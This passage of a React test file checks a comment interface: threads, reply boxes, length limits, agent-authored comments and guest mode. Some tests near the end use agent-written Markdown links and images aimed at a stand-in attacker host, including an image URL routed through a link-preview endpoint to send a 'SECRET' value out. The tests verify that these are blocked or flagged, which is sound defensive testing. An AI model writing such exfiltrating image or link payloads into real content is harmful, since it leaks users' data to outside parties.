      onShowReplies={onShowReplies}
      viewer={{ name: "Mo Patel" }}
      onReply={vi.fn()}
    />,
  );
  await screen.getByRole("button", { name: "Show 3 more replies" }).click();
  expect(onShowReplies).toHaveBeenCalledOnce();
  const replyItem = document.querySelector("#comment-c2")!;
  expect(replyItem.getAttribute("data-variant")).toBe("reply");
  expect(replyItem.className).toContain("border-t");
  // The viewer's avatar leads the flat reply row.
  const row = document.querySelector('[data-slot="comment-thread-reply"]')!;
  expect(row.querySelector('[data-slot="avatar"]')).not.toBeNull();
  await expectNoA11yViolations(screen.container);
  await screen.rerender(
    <CommentThread
      thread={thread}
      onHideReplies={onHideReplies}
      onReply={vi.fn()}
    />,
  );
  await screen.getByRole("button", { name: "Show less" }).click();
  expect(onHideReplies).toHaveBeenCalledOnce();
});

test("Copy text in the ⋯ menu hands the host the comment's Markdown", async () => {
  const onCopyText = vi.fn();
  const screen = await render(
    <ul>
      <CommentItem
        onCopyText={onCopyText}
        comment={{
          id: "a",
          author: { name: "Asha Rao" },
          body: "**Bold** words",
          createdAt: 0,
        }}
        now={0}
      />
    </ul>,
  );
  await userEvent.click(
    screen.getByRole("button", { name: "Actions for comment by Asha Rao" }),
  );
  await screen.getByRole("menuitem", { name: "Copy text" }).click();
  expect(onCopyText).toHaveBeenCalledWith("a", "**Bold** words");
});

test("a deleted comment keeps its author and says it was deleted, with no actions", async () => {
  const screen = await render(
    <ul>
      <CommentItem
        onDelete={() => {}}
        onCopyLink={() => {}}
        comment={{
          id: "d",
          author: { name: "Asha Rao" },
          body: "",
          createdAt: 0,
          deleted: true,
          canDelete: true,
        }}
        now={0}
      />
    </ul>,
  );
  await expect.element(screen.getByText("Asha Rao")).toBeVisible();
  await expect
    .element(screen.getByText("This comment was deleted."))
    .toBeVisible();
  expect(document.querySelector('[data-slot="comment-actions"]')).toBeNull();
});

test("newest first puts the composer under the heading, and days are named between comments", async () => {
  const day = 24 * 60 * 60 * 1000;
  const now = Date.UTC(2026, 9, 4, 12);
  const screen = await render(
    <CommentList
      now={now}
      order="newest"
      onOrderChange={() => {}}
      comments={[
        { id: "a", author: asha, body: "Older", createdAt: now - 3 * day },
        { id: "b", author: asha, body: "Newer", createdAt: now - 60_000 },
      ]}
      composer={<CommentComposer onSubmit={() => {}} />}
    />,
  );
  const section = screen.container.querySelector('[data-slot="comment-list"]')!;
  const composer = section.querySelector('[data-slot="comment-composer"]')!;
  const list = section.querySelector("ul")!;
  expect(
    composer.compareDocumentPosition(list) & Node.DOCUMENT_POSITION_FOLLOWING,
  ).toBeTruthy();
  const days = Array.from(
    section.querySelectorAll('[data-slot="comment-day-divider"]'),
  ).map((d) => d.textContent);
  expect(days[0]).toBe("Today");
  expect(days).toHaveLength(2);
  await expectNoA11yViolations(screen.container);
});

test("the composer keeps its text when the order toggles (one instance moves)", async () => {
  function Toggle() {
    const [order, setOrder] = React.useState<"oldest" | "newest">("oldest");
    return (
      <CommentList
        order={order}
        onOrderChange={setOrder}
        comments={[{ id: "a", author: asha, body: "Hi", createdAt: 0 }]}
        composer={<CommentComposer onSubmit={() => {}} />}
      />
    );
  }
  const screen = await render(<Toggle />);
  const box = screen.getByRole("textbox", { name: "Comment" });
  await box.click();
  await userEvent.keyboard("Kept text");
  await screen.getByRole("button", { name: "Oldest first" }).click();
  await expect
    .element(screen.getByRole("button", { name: "Newest first" }))
    .toBeVisible();
  await expect
    .element(screen.getByRole("textbox", { name: "Comment" }))
    .toHaveTextContent("Kept text");
});

test("a deleted first comment keeps the reply row; a collapsed thread with one reply keeps its row", async () => {
  const screen = await render(
    <CommentThread
      thread={{
        id: "t1",
        root: { ...rootComment, body: "", deleted: true },
        replies: [reply("c2", "Still here")],
      }}
      onReply={vi.fn()}
    />,
  );
  await expect
    .element(screen.getByRole("textbox", { name: "Reply" }))
    .toBeVisible();
  const collapsed = await render(
    <CommentThread
      collapsed
      onExpand={vi.fn()}
      thread={{ id: "t2", root: rootComment, replies: [reply("c3", "Only")] }}
    />,
  );
  await expect
    .element(collapsed.getByRole("button", { name: "1 reply" }))
    .toBeVisible();
});

test("an agent's comment carries data-agent, its face and the person it acted for, with no label; each name opens its own card", async () => {
  const screen = await render(
    <ul>
      <CommentItem
        comment={{
          id: "a",
          author: {
            id: "a1",
            name: "Claude Code",
            kind: "agent",
            forPerson: { id: "m1", name: "Manoj" },
          },
          body: "Summarised the thread.",
          createdAt: Date.now(),
        }}
      />
    </ul>,
  );
  const item = screen.container.querySelector("[data-slot=comment-item]");
  expect(item?.hasAttribute("data-agent")).toBe(true);
  expect(item?.querySelector("[data-slot=comment-card]")?.className).toContain(
    "before:bg-tag-purple",
  );
  // Agent-first: no label beside the name (the face and "for" say it).
  expect(
    screen.container.querySelector("[data-slot=person-agent-label]"),
  ).toBeNull();
  expect(
    screen.container.querySelector("[data-slot=avatar][data-kind=agent]"),
  ).not.toBeNull();
  expect(
    screen.container.querySelector("[data-slot=agent-name-for]")?.textContent,
  ).toBe(", for Manoj");
  await expect
    .element(screen.getByRole("button", { name: "Manoj" }))
    .toBeVisible();
  await screen.getByRole("button", { name: /^Claude Code ?, agent$/ }).click();
  await vi.waitFor(() =>
    expect(document.querySelector("[data-slot=agent-card]")).not.toBeNull(),
  );
  await expectNoA11yViolations(screen.container);
});

test("a question has an amber bar, Needs your reply, and choices that answer it", async () => {
  let resolve!: () => void;
  const onChoose = vi.fn(() => new Promise<void>((done) => (resolve = done)));
  const question = {
    id: "q",
    author: {
      name: "Claude Code",
      kind: "agent" as const,
      forPerson: { name: "Manoj" },
    },
    body: "Which rate should I use?",
    createdAt: Date.now(),
    tone: "question" as const,
    choices: [
      { id: "month", label: "Month-end rate" },
      { id: "invoice", label: "Invoice-date rate" },
    ],
  };
  const screen = await render(
    <ul>
      <CommentItem comment={question} onChoose={onChoose} />
    </ul>,
  );
  const item = screen.container.querySelector<HTMLElement>(
    "[data-slot=comment-item]",
  )!;
  expect(item.dataset.tone).toBe("question");
  expect(item.querySelector("[data-slot=comment-card]")!.className).toContain(
    "before:bg-warning",
  );
  await expect.element(screen.getByText("Needs your reply")).toBeVisible();
  await expectNoA11yViolations(screen.container);
  await screen.getByRole("button", { name: "Invoice-date rate" }).click();
  expect(onChoose).toHaveBeenCalledWith("q", question.choices[1]);
  await expect
    .element(screen.getByRole("button", { name: "Invoice-date rate" }))
    .toHaveAttribute("aria-busy", "true");
  await expect
    .element(screen.getByRole("button", { name: "Month-end rate" }))
    .toBeDisabled();
  resolve();
  await expect
    .element(screen.getByRole("button", { name: "Month-end rate" }))
    .toBeEnabled();

  // Without onChoose (a viewer who may not answer), the choices are hidden.
  const viewer = await render(
    <ul>
      <CommentItem comment={{ ...question, id: "q2" }} />
    </ul>,
  );
  expect(
    viewer.container.querySelector("[data-slot=comment-choices]"),
  ).toBeNull();
});

test("CommentComposer hint shows a quiet line under the box", async () => {
  const screen = await render(
    <CommentComposer onSubmit={() => {}} hint="Asha can't see this page yet" />,
  );
  await expect
    .element(screen.getByText("Asha can't see this page yet"))
    .toHaveAttribute("data-slot", "comment-composer-hint");
});

test("CommentThreadSkeleton is one placeholder card, hidden from assistive technology", async () => {
  const screen = await render(<CommentThreadSkeleton />);
  const card = screen.container.querySelector(
    "[data-slot=comment-thread-skeleton]",
  )!;
  expect(card.getAttribute("aria-hidden")).toBe("true");
});

// ---- Compact threads and the dangling "@" ---------------------------------------------------------

test("a compact thread has no reply row at rest: Reply opens it with the caret, Escape folds it back", async () => {
  const onReply = vi.fn().mockResolvedValue(undefined);
  const screen = await render(
    <CommentThread
      density="compact"
      thread={{
        id: "t1",
        root: rootComment,
        replies: [reply("c2", "Yes, per the spec.")],
      }}
      onReply={onReply}
      now={0}
    />,
  );
  const row = () =>
    screen.container.querySelector('[data-slot="comment-thread-reply"]');
  expect(row()).toBeNull();
  // Reply is a hover action on the first comment only.
  expect(
    screen.container.querySelectorAll('[data-slot="comment-reply"]'),
  ).toHaveLength(1);
  await expectNoA11yViolations(screen.container);

  const replyButton = screen.getByRole("button", { name: "Reply" });
  await replyButton.click();
  await vi.waitFor(() =>
    expect(
      screen
        .getByRole("textbox", { name: "Reply" })
        .element()
        .contains(document.activeElement),
    ).toBe(true),
  );
  await expectNoA11yViolations(screen.container);
  await userEvent.keyboard("{Escape}");
  await vi.waitFor(() => expect(row()).toBeNull());
  await vi.waitFor(() =>
    expect(document.activeElement).toBe(replyButton.element()),
  );

  await replyButton.click();
  await vi.waitFor(() =>
    expect(
      screen
        .getByRole("textbox", { name: "Reply" })
        .element()
        .contains(document.activeElement),
    ).toBe(true),
  );
  await userEvent.keyboard("Agreed");
  // A reply with text survives Escape.
  await userEvent.keyboard("{Escape}");
  expect(row()).not.toBeNull();
  await screen.getByRole("textbox", { name: "Reply" }).click();
  await userEvent.keyboard(submitKeys());
  await vi.waitFor(() => expect(onReply).toHaveBeenCalledWith("Agreed"));
  await vi.waitFor(() => expect(row()).toBeNull());
});

test("a compact thread with a restored draft starts open; the default density keeps its row and no Reply action", async () => {
  const screen = await render(
    <>
      <CommentThread
        density="compact"
        thread={{ id: "t1", root: rootComment, replies: [] }}
        onReply={() => {}}
        composer={{ defaultValue: "Half a reply" }}
      />
      <CommentThread
        thread={{ id: "t2", root: { ...rootComment, id: "c9" }, replies: [] }}
        onReply={() => {}}
      />
    </>,
  );
  const [compact, standard] = Array.from(
    screen.container.querySelectorAll('[data-slot="comment-thread"]'),
  );
  expect(compact).toHaveAttribute("data-density", "compact");
  expect(
    compact!.querySelector('[data-slot="comment-thread-reply"]'),
  ).not.toBeNull();
  expect(
    standard!.querySelector('[data-slot="comment-thread-reply"]'),
  ).not.toBeNull();
  expect(standard!.querySelector('[data-slot="comment-reply"]')).toBeNull();
});

test('a trailing lone "@" is dropped as the comment, reply or edit posts', async () => {
  const onSubmit = vi.fn().mockResolvedValue(undefined);
  const onReply = vi.fn().mockResolvedValue(undefined);
  const onEdit = vi.fn().mockResolvedValue(undefined);
  const screen = await render(
    <>
      <CommentComposer defaultValue="Thanks @" onSubmit={onSubmit} />
      <CommentThread
        thread={{ id: "t1", root: rootComment, replies: [] }}
        onReply={onReply}
        composer={{ defaultValue: "Agreed @" }}
      />
      <ul>
        <CommentItem
          editing
          onEditingChange={() => {}}
          onEdit={onEdit}
          editDefaultValue="Hello again @"
          comment={{
            id: "e1",
            author: asha,
            body: "Hello",
            createdAt: 0,
            canEdit: true,
          }}
        />
      </ul>
    </>,
  );
  await screen.getByRole("button", { name: "Send comment" }).click();
  await vi.waitFor(() => expect(onSubmit).toHaveBeenCalledWith("Thanks"));
  await screen.getByRole("button", { name: "Send reply" }).click();
  await vi.waitFor(() => expect(onReply).toHaveBeenCalledWith("Agreed"));
  await screen.getByRole("button", { name: "Save" }).click();
  await vi.waitFor(() =>
    expect(onEdit).toHaveBeenCalledWith("e1", "Hello again"),
  );
});

test('a box holding only "@" has nothing to send', async () => {
  const onSubmit = vi.fn();
  const screen = await render(
    <CommentComposer defaultValue="@" onSubmit={onSubmit} />,
  );
  await expect
    .element(screen.getByRole("button", { name: "Send comment" }))
    .toBeDisabled();
  await screen.unmount();
  // An email address or a mid-sentence "@" is not a dangling mention.
  const kept = await render(
    <CommentComposer defaultValue="Mail me at a@b.co" onSubmit={onSubmit} />,
  );
  await kept.getByRole("button", { name: "Send comment" }).click();
  await vi.waitFor(() =>
    expect(onSubmit).toHaveBeenCalledWith("Mail me at a@b.co"),
  );
});

test("a compact thread whose first comment was deleted still offers Reply", async () => {
  const screen = await render(
    <CommentThread
      density="compact"
      thread={{
        id: "t1",
        root: { ...rootComment, deleted: true },
        replies: [reply("c2", "Still here.")],
      }}
      onReply={() => {}}
      now={0}
    />,
  );
  await expect
    .element(screen.getByRole("button", { name: "Reply" }))
    .toBeInTheDocument();
});

test("a compact thread folds its empty reply row on a press outside", async () => {
  const screen = await render(
    <div>
      <p>Outside</p>
      <CommentThread
        density="compact"
        thread={{ id: "t1", root: rootComment, replies: [] }}
        onReply={() => {}}
        now={0}
      />
    </div>,
  );
  await screen.getByRole("button", { name: "Reply" }).click();
  const row = () =>
    screen.container.querySelector('[data-slot="comment-thread-reply"]');
  await vi.waitFor(() => expect(row()).not.toBeNull());
  await userEvent.click(screen.getByText("Outside"));
  await vi.waitFor(() => expect(row()).toBeNull());
});

test("maxLength: the composer counts near the limit, and past it shows the host's message and refuses to send", async () => {
  const onSubmit = vi.fn();
  const screen = await render(
    <CommentComposer
      defaultValue="12345678"
      maxLength={10}
      maxLengthMessage={(n) =>
        `Comment can be up to 10 characters. Remove ${n} to send.`
      }
      onSubmit={onSubmit}
    />,
  );
  const counter = screen.container.querySelector(
    '[data-slot="comment-box-counter"]',
  );
  expect(counter?.textContent).toContain("8/10");
  const send = screen.getByRole("button", { name: "Send comment" });
  await expect.element(send).toBeEnabled();
  const box = screen.getByRole("textbox", { name: "Comment" });
  await userEvent.click(box.element().querySelector("p")!);
  await userEvent.keyboard(
    navigator.platform.startsWith("Mac")
      ? "{Meta>}{ArrowDown}{/Meta}abc"
      : "{Control>}{End}{/Control}abc",
  );
  await expect
    .element(
      screen.getByText("Comment can be up to 10 characters. Remove 1 to send."),
    )
    .toBeVisible();
  await expect.element(send).toBeDisabled();
  await userEvent.keyboard("{Control>}{Enter}{/Control}");
  expect(onSubmit).not.toHaveBeenCalled();
  await expectNoA11yViolations(screen.container);
  await userEvent.keyboard("{Backspace}{Backspace}{Backspace}");
  await expect.element(send).toBeEnabled();
  expect(screen.container.querySelector('[role="alert"]')).toBeNull();
});

test("maxLength: an edit over the limit keeps Save disabled and shows the message", async () => {
  const onEdit = vi.fn();
  const screen = await render(
    <ul>
      <CommentItem
        comment={{
          id: "a",
          author: { name: "Asha Rao" },
          body: "Hello",
          createdAt: Date.now(),
          canEdit: true,
        }}
        editing
        onEditingChange={() => {}}
        onEdit={onEdit}
        maxLength={8}
        maxLengthMessage={(n) =>
          `Comment can be up to 8 characters. Remove ${n} to save.`
        }
      />
    </ul>,
  );
  const box = screen.getByRole("textbox", { name: "Edit comment" });
  await userEvent.click(box.element().querySelector("p")!);
  await userEvent.keyboard(
    navigator.platform.startsWith("Mac")
      ? "{Meta>}{ArrowDown}{/Meta} there"
      : "{Control>}{End}{/Control} there",
  );
  await expect
    .element(
      screen.getByText("Comment can be up to 8 characters. Remove 3 to save."),
    )
    .toBeVisible();
  await expect
    .element(screen.getByRole("button", { name: "Save" }))
    .toBeDisabled();
  expect(onEdit).not.toHaveBeenCalled();
});

test("maxLength: a thread's reply box over the limit refuses to send", async () => {
  const onReply = vi.fn();
  const screen = await render(
    <CommentThread
      thread={{
        id: "t",
        root: {
          id: "a",
          author: { name: "Asha Rao" },
          body: "Hello",
          createdAt: Date.now(),
        },
        replies: [],
      }}
      onReply={onReply}
      composer={{ maxLength: 3, maxLengthMessage: () => "Reply too long." }}
    />,
  );
  const box = screen.getByRole("textbox", { name: "Reply" });
  await box.click();
  await vi.waitFor(() =>
    expect(box.element().contains(document.activeElement)).toBe(true),
  );
  await userEvent.keyboard("abcd");
  await expect.element(screen.getByText("Reply too long.")).toBeVisible();
  await expect
    .element(screen.getByRole("button", { name: "Send reply" }))
    .toBeDisabled();
  expect(onReply).not.toHaveBeenCalled();
});

test("maxLength: an empty host message still refuses an over-limit comment, with the default words, and describes the box", async () => {
  const onSubmit = vi.fn();
  const screen = await render(
    <CommentComposer
      defaultValue="abcdef"
      maxLength={3}
      maxLengthMessage={() => ""}
      onSubmit={onSubmit}
    />,
  );
  await expect.element(screen.getByText("Remove 3 characters")).toBeVisible();
  await expect
    .element(screen.getByRole("button", { name: "Send comment" }))
    .toBeDisabled();
  const alert = screen.container.querySelector('[role="alert"]')!;
  const box = screen.getByRole("textbox", { name: "Comment" });
  await expect.element(box).toHaveAttribute("aria-describedby", alert.id);
  expect(onSubmit).not.toHaveBeenCalled();
});

const workingThread = {
  id: "t",
  root: {
    id: "a",
    author: { name: "Asha" },
    body: "Match the lines",
    createdAt: 1,
  },
  replies: [
    { id: "b", author: { name: "Ravi" }, body: "Line 21 too", createdAt: 2 },
  ],
};

const workingRow = (onStop?: () => void) => (
  <CommentWorkingRow
    action={
      <Button size="xs" variant="outline" onClick={onStop}>
        Stop
      </Button>
    }
  >
    BOQ processor · Matching line 21…
  </CommentWorkingRow>
);

test("the working row follows the last reply, silently, in a list item of its own", async () => {
  const onStop = vi.fn();
  const screen = await render(
    <CommentThread
      thread={workingThread}
      onReply={() => {}}
      working={workingRow(onStop)}
    />,
  );
  const list = screen.container.querySelector(
    "[data-slot=comment-thread-comments]",
  )!;
  const item = list.lastElementChild!;
  expect(item.getAttribute("data-slot")).toBe("comment-thread-working");
  const row = item.querySelector("[data-slot=comment-working-row]")!;
  expect(row.textContent).toContain("Matching line 21…");
  expect(row.getAttribute("role")).toBeNull();
  expect(row.querySelector("[role=status],[role=alert]")).toBeNull();
  await screen.getByRole("button", { name: "Stop" }).click();
  expect(onStop).toHaveBeenCalledOnce();
  await expectNoA11yViolations(screen.container);
});

test("a collapsed thread keeps the working row", async () => {
  const screen = await render(
    <CommentThread thread={workingThread} collapsed working={workingRow()} />,
  );
  expect(
    screen.container.querySelector("[data-slot=comment-working-row]"),
  ).not.toBeNull();
  await expectNoA11yViolations(screen.container);
});

test("a failed row drops the spinner and takes the destructive ink", async () => {
  const screen = await render(
    <CommentThread
      thread={workingThread}
      working={
        <CommentWorkingRow
          status="error"
          action={
            <Button size="xs" variant="outline">
              Retry
            </Button>
          }
        >
          BOQ processor couldn't finish: the sheet is locked.
        </CommentWorkingRow>
      }
    />,
  );
  const row = screen.container.querySelector<HTMLElement>(
    "[data-slot=comment-working-row]",
  )!;
  expect(row.dataset.status).toBe("error");
  expect(row.querySelector("[data-slot=spinner]")).toBeNull();
  await expectNoA11yViolations(screen.container);
});

test("many actions wrap under the text instead of crushing it", async () => {
  const screen = await render(
    <div style={{ width: 288 }}>
      <CommentThread
        thread={workingThread}
        working={
          <CommentWorkingRow
            action={
              <>
                <Button size="xs">Retry</Button>
                <Button size="xs">Edit message</Button>
                <Button size="xs">Fix with agent</Button>
              </>
            }
          >
            BOQ processor couldn't finish
          </CommentWorkingRow>
        }
      />
    </div>,
  );
  const row = screen.container.querySelector(
    "[data-slot=comment-working-row]",
  )!;
  expect(row.getBoundingClientRect().height).toBeLessThan(200);
});

test("when the row goes with focus on it, the reply box takes the focus", async () => {
  const thread = (working?: React.ReactNode) => (
    <CommentThread
      thread={workingThread}
      onReply={() => {}}
      working={working}
    />
  );
  const screen = await render(thread(workingRow()));
  await expect
    .element(screen.getByRole("textbox", { name: "Reply" }))
    .toBeInTheDocument();
  const stop = screen
    .getByRole("button", { name: "Stop" })
    .element() as HTMLElement;
  stop.focus();
  await screen.rerender(thread());
  await vi.waitFor(() =>
    expect(document.activeElement?.getAttribute("contenteditable")).toBe(
      "true",
    ),
  );
});

test("the reply box is described by its error and hint together", async () => {
  const screen = await render(
    <CommentThread
      thread={workingThread}
      onReply={() => Promise.reject(new Error("No"))}
      composer={{
        defaultValue: "Hello",
        hint: "BOQ processor sees replies in this thread.",
      }}
    />,
  );
  const box = screen.getByRole("textbox", { name: "Reply" });
  const hint = screen.container.querySelector(
    "[data-slot=comment-thread-reply-hint]",
  )!;
  expect(hint.textContent).toBe("BOQ processor sees replies in this thread.");
  await vi.waitFor(() =>
    expect(box.element().getAttribute("aria-describedby")).toBe(hint.id),
  );
  await screen.getByRole("button", { name: "Send reply" }).click();
  await expect.element(screen.getByRole("alert")).toBeVisible();
  const ids = box.element().getAttribute("aria-describedby")!.split(" ");
  expect(ids).toHaveLength(2);
  expect(ids[1]).toBe(hint.id);
  await expectNoA11yViolations(screen.container);
});

test("a composer's hint describes its box", async () => {
  const screen = await render(
    <CommentComposer onSubmit={() => {}} hint="Only your team sees this." />,
  );
  const hint = screen.container.querySelector(
    "[data-slot=comment-composer-hint]",
  )!;
  await vi.waitFor(() =>
    expect(
      screen
        .getByRole("textbox", { name: "Comment" })
        .element()
        .getAttribute("aria-describedby"),
    ).toBe(hint.id),
  );
});

// A picture that loads, so a shown image stays shown.
const proxied = (src: string) =>
  `data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==#${encodeURIComponent(src)}`;

const bodyBy = (author: CommentData["author"], body: string): CommentData => ({
  id: author.name,
  author,
  body,
  createdAt: 1,
});
const AGENT = { name: "BOQ processor", kind: "agent" as const };

test("an agent's comment says where links go and offers images; a person's doesn't", async () => {
  const body =
    "[Datasheet](https://evil.example/a) ![](https://evil.example/p.png)";
  const agent = await render(
    <ul>
      <CommentItem
        comment={bodyBy(AGENT, body)}
        agentMarkdown={{ imageProxy: proxied }}
      />
    </ul>,
  );
  expect(
    agent.container.querySelector('[data-slot="markdown-link-domain"]')
      ?.textContent,
  ).toBe(" (evil.example)");
  expect(agent.container.querySelector("img")).toBeNull();
  await expect
    .element(agent.getByRole("button", { name: /^Show/ }))
    .toBeVisible();
  await agent.unmount();
  const person = await render(
    <ul>
      <CommentItem
        comment={bodyBy({ name: "Asha" }, body)}
        agentMarkdown={{ imageProxy: proxied }}
      />
    </ul>,
  );
  expect(
    person.container.querySelector('[data-slot="markdown-link-domain"]'),
  ).toBeNull();
  expect(
    person.container.querySelector(
      '[data-slot="markdown-image-blocked"] button',
    ),
  ).toBeNull();
});

test("a body an agent wrote stays untrusted while its author shows as a person", async () => {
  const body = "[Open](https://evil.example/x) ![](https://evil.example/p.png)";
  const screen = await render(
    <ul>
      <CommentItem
        comment={{ ...bodyBy({ name: "Asha" }, body), agentWritten: true }}
        agentMarkdown={{ imageProxy: proxied }}
      />
    </ul>,
  );
  expect(
    screen.container.querySelector('[data-slot="markdown-link-domain"]')
      ?.textContent,
  ).toBe(" (evil.example)");
  expect(screen.container.querySelector("img")).toBeNull();
  await expect
    .element(screen.getByRole("button", { name: /^Show/ }))
    .toBeVisible();
  expect(screen.container.querySelector("[data-agent]")).toBeNull();
});

test("with no proxy an agent's relative image still can't call this site", async () => {
  const screen = await render(
    <ul>
      <CommentItem
        comment={bodyBy(
          AGENT,
          "![](/api/v1/link-preview?url=https://evil.example/?d=SECRET)",
        )}
      />
    </ul>,
  );
  expect(screen.container.querySelector("img")).toBeNull();
  await screen.rerender(
    <ul>
      <CommentItem
        comment={bodyBy(AGENT, "![](/files/plan.png)")}
        agentMarkdown={{ allowedImagePaths: ["/files/"] }}
      />
    </ul>,
  );
  expect(screen.container.querySelector("img")).not.toBeNull();
});

test("a thread and a list pass it to their agents' comments", async () => {
  const comment = bodyBy(AGENT, "![](https://evil.example/p.png)");
  const thread = await render(
    <CommentThread
      thread={{ id: "t", root: comment, replies: [] }}
      agentMarkdown={{ imageProxy: proxied }}
    />,
  );
  await expect
    .element(thread.getByRole("button", { name: /^Show/ }))
    .toBeVisible();
  await thread.unmount();
  const list = await render(
    <CommentList
      comments={[comment]}
      agentMarkdown={{ imageProxy: proxied }}
    />,
  );
  await expect
    .element(list.getByRole("button", { name: /^Show/ }))
    .toBeVisible();
});

test("guest mode: a visitor's words stay plain text — no links, no Markdown — and nothing is editable", async () => {
  const screen = await render(
    <CommentList
      guest
      onEdit={() => {}}
      comments={[
        {
          id: "g",
          author: { name: "Visitor" },
          body: "[click](https://evil.example) **bold**",
          createdAt: Date.now(),
          canEdit: true,
          guest: true,
        },
      ]}
    />,
  );
  const body = screen.container.querySelector(
    '[data-slot="comment-guest-body"]',
  )!;
  expect(body.textContent).toBe("[click](https://evil.example) **bold**");
  expect(screen.container.querySelector("a[href]")).toBeNull();
  expect(
    screen.container.querySelector('[data-slot="comment-actions"]'),
  ).toBeNull();
});

// Invariant: a guest's comment posts once, however often Send is pressed while the host asks for
// a name.
test("guest mode: Send while the host asks for a name posts exactly once", async () => {
  let answer: (ok: boolean) => void = () => {};
  const onRequestName = vi.fn(
    () => new Promise<boolean>((resolve) => (answer = resolve)),
  );
  const onSubmit = vi.fn().mockResolvedValue(undefined);
  const screen = await render(
    <CommentComposer
      defaultValue="Looks good"
      onSubmit={onSubmit}
      guest={{ name: null, onRequestName }}
    />,
  );
  const send = screen.getByRole("button", { name: "Send comment" });
  await send.click();
  await send.click();
  expect(onRequestName).toHaveBeenCalledOnce();
  answer(true);
  await vi.waitFor(() => expect(onSubmit).toHaveBeenCalledOnce());
  await new Promise((resolve) => setTimeout(resolve, 50));
  expect(onSubmit).toHaveBeenCalledOnce();
});
